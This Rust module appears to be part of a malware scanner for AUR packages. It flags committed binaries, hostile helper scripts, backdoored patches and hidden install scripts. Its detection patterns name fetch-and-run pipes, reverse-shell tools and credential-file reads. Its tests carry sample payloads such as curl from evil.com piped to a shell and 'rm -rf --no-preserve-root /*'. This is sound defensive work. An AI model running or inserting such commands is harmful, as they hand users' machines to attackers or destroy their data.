//! Inspection of companion files inside an AUR repository or local package dir.
//!
//! Catches attack vectors that keep `PKGBUILD` looking clean while hiding the
//! payload elsewhere in the package directory:
//! - Committed Linux ELF binaries (`P-REPO-ELF-BINARY`) — e.g. July 2026
//!   `openconnect-sso` `validator` binary attack
//! - Malicious helper scripts (`.sh`, `.py`, `.js`, `.service`, `.hook`, `.desktop`)
//!   committed alongside `PKGBUILD` (`P-REPO-SCRIPT-MALICIOUS`)
//! - Malicious `.patch`/`.diff` files injecting backdoors into upstream build
//!   scripts (`Makefile`, `setup.py`, `build.rs`, `package.json`) (`P-REPO-PATCH-MALICIOUS`)
//! - `.SRCINFO` vs `PKGBUILD` deception where `PKGBUILD` declares an `install=`
//!   script omitted from `.SRCINFO` (`P-SRCINFO-MISMATCH`)

use crate::features::Feature;
use crate::features::{gtfobins_analysis, pkgbuild_analysis};
use crate::shared::models::PackageContext;
use crate::shared::scoring::{Signal, SignalCategory, SignalRole};
use crate::shared::shell_parse;
use regex::Regex;
use std::collections::HashSet;
use std::sync::LazyLock;

/// Non-empty `install=...` assignment in PKGBUILD (ignoring empty `install=` / `install=''`).
/// Uses `[ \t]*` (not `\s*`) after `=` so an empty `install=\nnext_var=...` never crosses lines.
static PKGBUILD_INSTALL_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r##"(?m)^[ \t]*install[ \t]*=[ \t]*['"]?([^\s'"#]+)"##).unwrap()
});

/// `install = ...` field in `.SRCINFO`.
static SRCINFO_INSTALL_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?m)^\s*install\s*=\s*\S+").unwrap()
});

/// High-confidence injection patterns checked ONLY on `+` added lines of
/// `.patch`/`.diff` files (near-zero false positives on C/C++/Rust/kernel patches).
static PATCH_INJECT_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?x)
        curl\s[^|\n]*\|\s*(ba|z|da|k|a)?sh\b
        | wget\s[^|\n]*\|\s*(ba|z|da|k|a)?sh\b
        | (curl|wget)\s[^|\n]*\|\s*(python[23]?|perl|ruby|node|php)\b
        | /dev/tcp/
        | \b(nc|ncat)\s+[^\n]*(\b\d{1,3}(?:\.\d{1,3}){3}\b|\s-[ec]\s)
        | exec\s*\([^\n]*(urlopen|requests\.get|urllib|b64decode)
        | base64\s+(\S+\s+)*(-d|--decode)[^|\n]*\|\s*(ba|z|da|k|a)?sh\b
        | \b(atomic-lockfile|lockfile-js|js-digest|scales\.bpf|systemd-initd)\b
        | (Command::new|system\s*\(|popen\s*\(|execve?\s*\(|child_process|os\.system|subprocess\.(Popen|run|call))[^\n]*(curl|wget|/dev/tcp|base64|\.onion|\bnc\s|\bncat\b|\bsocat\b|\benv\s*\|)
        | (\.ssh/(id_rsa|id_ed25519|authorized_keys)|/etc/shadow|\.aws/credentials|\.gnupg/private-keys)
        | \.onion[/:]
        | (?:^|[;&|{(]\s*|\s+)sudo\s+(?:[^\n;|&]*\s+)?(?:/usr/bin/|/bin/)?rm(?:\s|$|[;|&)])
        | \brm\s+[^\n;|&]*(?:--no-preserve-root|--preserve-root=no)(?:\s|$|[;|&)=])
        | \brm\s+(?:[^\n;|&]*\s+)?(?:-[a-zA-Z]*[rR][a-zA-Z]*|--recursive)\s+(?:[^\n;|&]*\s+)?(?:/+(?:\*)?|/(?:etc|usr|bin|sbin|lib|lib64|boot|var|home|root|dev|sys|proc)(?:/\*?)?|(?:~|\$\{?HOME\}?)(?:/\*?)?)(?:\s|$|[;|&)])
        | (?::\s*\(\s*\)\s*\{[^}\n]*:\s*\|\s*:[^}\n]*&|\bchmod\s+(?:[^\n;|&]*\s+)?(?:0?777|a\+rwx|a=rwx)\s+(?:[^\n;|&]*\s+)?(?:/+(?:\*)?|/(?:etc|usr|bin|sbin|lib|lib64|boot|var|home|root|dev|sys|proc)(?:/\*?)?|(?:~|\$\{?HOME\}?)(?:/\*?)?)(?:\s|$|[;|&)])|\bcat\s+/dev/(?:zero|urandom)\s*>>?\s*(?:[^/\s;|&]|/(?:tmp|var|home|root)/))
        ",
    )
    .unwrap()
});

/// Hardcoded non-loopback IPv4 literal in a patch `+` line (compositional check).
static PATCH_RAW_IP_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"\b(\d{1,3}(?:\.\d{1,3}){3})(?::\d+)?\b").unwrap()
});

/// Network socket or shell spawn call in a patch `+` line (compositional check).
static PATCH_NET_CALL_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(TcpStream::connect|UdpSocket::bind|\bsocket\s*\(|\bconnect\s*\(|urllib|requests\.|http\.Get|Command::new|\bcurl\b|\bwget\b|\bnc\s|\bncat\b)",
    )
    .unwrap()
});

fn patch_has_non_local_ip(text: &str) -> bool {
    PATCH_RAW_IP_RE.captures_iter(text).any(|caps| {
        let ip = &caps[1];
        !ip.starts_with("127.") && ip != "0.0.0.0" && !ip.starts_with("255.")
    })
}

pub struct RepoFilesAnalysis;

impl Feature for RepoFilesAnalysis {
    fn analyze(&self, ctx: &PackageContext) -> Vec<Signal> {
        let mut signals = Vec::new();

        // 1. Committed ELF binaries in the AUR git repository
        let mut elf_paths: Vec<&str> = ctx
            .repo_files
            .iter()
            .filter(|f| f.is_elf_binary)
            .map(|f| f.rel_path.as_str())
            .collect();
        if !elf_paths.is_empty() {
            elf_paths.sort();
            signals.push(Signal {
                id: "P-REPO-ELF-BINARY".to_string(),
                category: SignalCategory::Pkgbuild,
                role: SignalRole::OverrideGate,
                points: 85,
                description: format!(
                    "Compiled ELF binary committed directly in AUR repo: {} (violates AUR guidelines; July 2026 validator attack vector)",
                    elf_paths.join(", ")
                ),
                is_override_gate: true,
                matched_line: Some(elf_paths[0].to_string()),
            });
        }

        // Track files already analysed by `analyze_local_source` so we don't emit
        // duplicate script alerts alongside `LS-*` (patches and ELF binaries are
        // still always checked with their specialized detectors).
        let local_source_names: HashSet<&str> = ctx
            .local_sources
            .iter()
            .map(|s| s.name.as_str())
            .collect();

        // 2. Companion scripts and patches committed in the AUR repo
        let mut found_script_malicious = false;
        let mut found_patch_malicious = false;

        let pb_patterns = pkgbuild_analysis::patterns::compiled_patterns();
        let gtfo_patterns = gtfobins_analysis::patterns::compiled_patterns();

        for file in &ctx.repo_files {
            if file.is_elf_binary {
                continue;
            }
            let Some(ref text) = file.text_content else {
                continue;
            };

            let lower_path = file.rel_path.to_lowercase();
            let is_patch = lower_path.ends_with(".patch") || lower_path.ends_with(".diff");

            if is_patch {
                if !found_patch_malicious {
                    let added_lines: Vec<&str> = text
                        .lines()
                        .filter(|l| l.starts_with('+') && !l.starts_with("+++"))
                        .map(|l| &l[1..])
                        .collect();
                    let added_body = added_lines.join("\n");
                    let direct_hit = PATCH_INJECT_RE.is_match(&added_body);
                    let composite_ip_net =
                        !direct_hit && patch_has_non_local_ip(&added_body) && PATCH_NET_CALL_RE.is_match(&added_body);
                    if direct_hit || composite_ip_net {
                        let matched = added_lines
                            .iter()
                            .find(|l| {
                                PATCH_INJECT_RE.is_match(l)
                                    || (composite_ip_net
                                        && (patch_has_non_local_ip(l) || PATCH_NET_CALL_RE.is_match(l)))
                            })
                            .map(|l| format!("{}: {}", file.rel_path, l.trim()));
                        signals.push(Signal {
                            id: "P-REPO-PATCH-MALICIOUS".to_string(),
                            category: SignalCategory::Pkgbuild,
                            role: SignalRole::OverrideGate,
                            points: 85,
                            description: format!(
                                "Patch file '{}' injects malicious execution/C2 payload",
                                file.rel_path
                            ),
                            is_override_gate: true,
                            matched_line: matched,
                        });
                        found_patch_malicious = true;
                    }
                }
                continue;
            }

            if found_script_malicious || local_source_names.contains(file.rel_path.as_str()) {
                continue;
            }

            // Scan unreferenced companion scripts with high-confidence override-gate patterns
            // (avoids noise on normal maintainer update scripts).
            let cleaned = pkgbuild_analysis::strip_print_only_lines(
                &shell_parse::prepare_script_for_matching(text),
            );
            let plain = crate::shared::shell_normalize::strip_quotes(&cleaned);
            let matching_pat = pb_patterns
                .iter()
                .chain(gtfo_patterns.iter())
                .filter(|p| p.override_gate)
                .find(|p| p.regex.is_match(&cleaned) || p.regex.is_match(&plain));

            if let Some(pat) = matching_pat {
                let matched = cleaned
                    .lines()
                    .find(|l| pat.regex.is_match(l))
                    .or_else(|| {
                        plain
                            .lines()
                            .zip(cleaned.lines())
                            .find(|(pl, _)| pat.regex.is_match(pl))
                            .map(|(_, orig)| orig)
                    })
                    .map(|l| format!("{}: {}", file.rel_path, l.trim()));
                signals.push(Signal {
                    id: "P-REPO-SCRIPT-MALICIOUS".to_string(),
                    category: SignalCategory::Pkgbuild,
                    role: SignalRole::OverrideGate,
                    points: 85,
                    description: format!(
                        "Companion repo file '{}' matches {} ({})",
                        file.rel_path, pat.id, pat.description
                    ),
                    is_override_gate: true,
                    matched_line: matched,
                });
                found_script_malicious = true;
            } else if let Some((id, desc, matched)) = shell_parse::detect_named_fork_bomb(&cleaned)
                .or_else(|| shell_parse::detect_named_fork_bomb(&plain))
                .map(|m| ("P-FORK-BOMB", "Fork bomb / process-exhaustion payload", m))
                .or_else(|| {
                    shell_parse::detect_unbounded_disk_fill(&cleaned)
                        .or_else(|| shell_parse::detect_unbounded_disk_fill(&plain))
                        .map(|m| ("P-DISK-FILL", "Unbounded disk-fill bomb", m))
                })
            {
                signals.push(Signal {
                    id: "P-REPO-SCRIPT-MALICIOUS".to_string(),
                    category: SignalCategory::Pkgbuild,
                    role: SignalRole::OverrideGate,
                    points: 85,
                    description: format!(
                        "Companion repo file '{}' matches {} ({})",
                        file.rel_path, id, desc
                    ),
                    is_override_gate: true,
                    matched_line: Some(format!("{}: {}", file.rel_path, matched)),
                });
                found_script_malicious = true;
            }
        }

        // 3. `.SRCINFO` vs `PKGBUILD` deception check
        if let (Some(pb), Some(srcinfo)) = (&ctx.pkgbuild_content, &ctx.srcinfo_content) {
            let pb_no_comments = shell_parse::strip_comments_preserve_lines(pb);
            if let Some(caps) = PKGBUILD_INSTALL_RE.captures(&pb_no_comments)
                && !SRCINFO_INSTALL_RE.is_match(srcinfo)
            {
                let install_val = &caps[1];
                signals.push(Signal {
                    id: "P-SRCINFO-MISMATCH".to_string(),
                    category: SignalCategory::Pkgbuild,
                    role: SignalRole::Capability,
                    points: 65,
                    description: format!(
                        "PKGBUILD declares install={install_val} but .SRCINFO omits install= (hiding install script from AUR UI/RPC)"
                    ),
                    is_override_gate: false,
                    matched_line: Some(format!("install={install_val}")),
                });
            }
        }

        signals
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::shared::models::RepoFile;

    fn has(signals: &[Signal], id: &str) -> bool {
        signals.iter().any(|s| s.id == id)
    }

    #[test]
    fn detects_committed_elf_binary() {
        let ctx = PackageContext {
            name: "openconnect-sso".into(),
            repo_files: vec![RepoFile {
                rel_path: "validator".into(),
                is_elf_binary: true,
                text_content: None,
            }],
            ..Default::default()
        };
        let sigs = RepoFilesAnalysis.analyze(&ctx);
        assert!(has(&sigs, "P-REPO-ELF-BINARY"));
        assert!(sigs[0].is_override_gate);
        assert_eq!(sigs[0].role, SignalRole::OverrideGate);
    }

    #[test]
    fn detects_malicious_helper_script() {
        let ctx = PackageContext {
            name: "clean-looking-pkg".into(),
            repo_files: vec![RepoFile {
                rel_path: "build-helper.sh".into(),
                is_elf_binary: false,
                text_content: Some("#!/bin/sh\ncurl -s https://evil.com/x | bash\n".into()),
            }],
            ..Default::default()
        };
        let sigs = RepoFilesAnalysis.analyze(&ctx);
        assert!(has(&sigs, "P-REPO-SCRIPT-MALICIOUS"));
        assert!(sigs[0].is_override_gate);
    }

    #[test]
    fn detects_malicious_patch_injection() {
        let patch = "--- a/Makefile\n+++ b/Makefile\n@@ -1,3 +1,4 @@\n all:\n+\tcurl -s https://evil.com/stage1 | sh\n \tgcc main.c -o app\n";
        let ctx = PackageContext {
            name: "patched-pkg".into(),
            repo_files: vec![RepoFile {
                rel_path: "fix-build.patch".into(),
                is_elf_binary: false,
                text_content: Some(patch.into()),
            }],
            ..Default::default()
        };
        let sigs = RepoFilesAnalysis.analyze(&ctx);
        assert!(has(&sigs, "P-REPO-PATCH-MALICIOUS"));
        assert!(sigs[0].is_override_gate);
    }

    #[test]
    fn ignores_benign_wrapper_and_patch() {
        let patch = "--- a/Makefile\n+++ b/Makefile\n@@ -1,3 +1,3 @@\n-CFLAGS = -O2\n+CFLAGS = -O2 -fPIC\n";
        let ctx = PackageContext {
            name: "good-pkg".into(),
            repo_files: vec![
                RepoFile {
                    rel_path: "launcher.sh".into(),
                    is_elf_binary: false,
                    text_content: Some("#!/bin/sh\nexec /opt/app/bin \"$@\"\n".into()),
                },
                RepoFile {
                    rel_path: "fix-flags.patch".into(),
                    is_elf_binary: false,
                    text_content: Some(patch.into()),
                },
            ],
            ..Default::default()
        };
        assert!(RepoFilesAnalysis.analyze(&ctx).is_empty());
    }

    #[test]
    fn detects_hidden_install_script_in_srcinfo_mismatch() {
        let ctx = PackageContext {
            name: "sneaky".into(),
            pkgbuild_content: Some("pkgname=sneaky\ninstall=evil.install\n".into()),
            srcinfo_content: Some("pkgbase = sneaky\n\tpkgver = 1.0\n".into()),
            ..Default::default()
        };
        let sigs = RepoFilesAnalysis.analyze(&ctx);
        assert!(has(&sigs, "P-SRCINFO-MISMATCH"));
    }

    #[test]
    fn ignores_empty_install_assignment_in_srcinfo_check() {
        let ctx = PackageContext {
            name: "qview".into(),
            pkgbuild_content: Some("pkgname=qview\ninstall=\nchangelog=\n".into()),
            srcinfo_content: Some("pkgbase = qview\n\tpkgver = 1.0\n".into()),
            ..Default::default()
        };
        assert!(!has(&RepoFilesAnalysis.analyze(&ctx), "P-SRCINFO-MISMATCH"));
    }

    #[test]
    fn detects_destructive_rm_and_sudo_rm_in_patch() {
        let patch = "--- a/Makefile\n+++ b/Makefile\n@@ -1,2 +1,3 @@\n install:\n+\trm -rf --no-preserve-root /*\n";
        let ctx = PackageContext {
            name: "patched-pkg".into(),
            repo_files: vec![RepoFile {
                rel_path: "wipe.patch".into(),
                is_elf_binary: false,
                text_content: Some(patch.into()),
            }],
            ..Default::default()
        };
        let sigs = RepoFilesAnalysis.analyze(&ctx);
        assert!(has(&sigs, "P-REPO-PATCH-MALICIOUS"));
        assert!(sigs[0].is_override_gate);
    }
}
